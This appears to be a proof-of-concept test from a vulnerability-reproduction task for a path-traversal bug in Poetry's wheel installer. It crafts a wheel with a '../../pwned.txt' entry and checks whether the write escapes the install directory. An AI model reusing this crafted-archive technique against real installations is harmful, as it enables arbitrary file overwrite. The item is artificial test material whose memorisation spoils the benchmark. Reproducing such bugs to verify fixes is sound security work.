"""PoC for CVE-2026-34591 (CWE-22) — Poetry wheel path traversal / arbitrary file write.

A crafted wheel containing a `../../pwned.txt` entry is installed via Poetry's
WheelDestination. The UNPATCHED write_to_fs joins the untrusted entry path directly
onto the scheme dir, so the file lands OUTSIDE the target directory (arbitrary write).

The GOLD fix resolves the target path and raises ValueError when it escapes the
target directory, so nothing is written outside.

VULNERABLE -> file written outside target dir -> POC_EXPLOIT_SUCCEEDED
PATCHED    -> ValueError, no outside write     -> POC_BLOCKED
"""
import sys
import tempfile
import zipfile
from pathlib import Path

from installer import install
from installer.sources import WheelFile

from poetry.installation.wheel_installer import WheelDestination


def test_poetry_wheel_path_traversal():
    root = Path(tempfile.mkdtemp(prefix="poetry-poc-"))
    wheel = root / "evil-0.1-py3-none-any.whl"
    base = root / "venv" / "lib" / "pythonX" / "site-packages"
    for d in [base, root / "venv/scripts", root / "venv/headers", root / "venv/data"]:
        d.mkdir(parents=True, exist_ok=True)

    files = {
        "evil/__init__.py": b"",
        "../../pwned.txt": b"owned\n",
        "evil-0.1.dist-info/WHEEL": b"Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
        "evil-0.1.dist-info/METADATA": b"Metadata-Version: 2.1\nName: evil\nVersion: 0.1\n",
    }
    files["evil-0.1.dist-info/RECORD"] = (
        "\n".join([f"{k},," for k in files] + ["evil-0.1.dist-info/RECORD,,"]) + "\n"
    ).encode()

    with zipfile.ZipFile(wheel, "w") as z:
        for k, v in files.items():
            z.writestr(k, v)

    dest = WheelDestination(
        {
            "purelib": str(base),
            "platlib": str(base),
            "scripts": str(root / "venv/scripts"),
            "headers": str(root / "venv/headers"),
            "data": str(root / "venv/data"),
        },
        interpreter=sys.executable,
        script_kind="posix",
    )

    blocked = False
    try:
        with WheelFile.open(wheel) as src:
            install(src, dest, {"INSTALLER": b"PoC"})
    except ValueError as exc:
        blocked = True
        reason = str(exc)

    out = (base / "../../pwned.txt").resolve()
    if out.exists() and not blocked:
        print("POC_EXPLOIT_SUCCEEDED", out)
    elif blocked and not out.exists():
        print("POC_BLOCKED", reason)
    else:
        print("POC_BLOCKED inconsistent exists=%s blocked=%s" % (out.exists(), blocked))
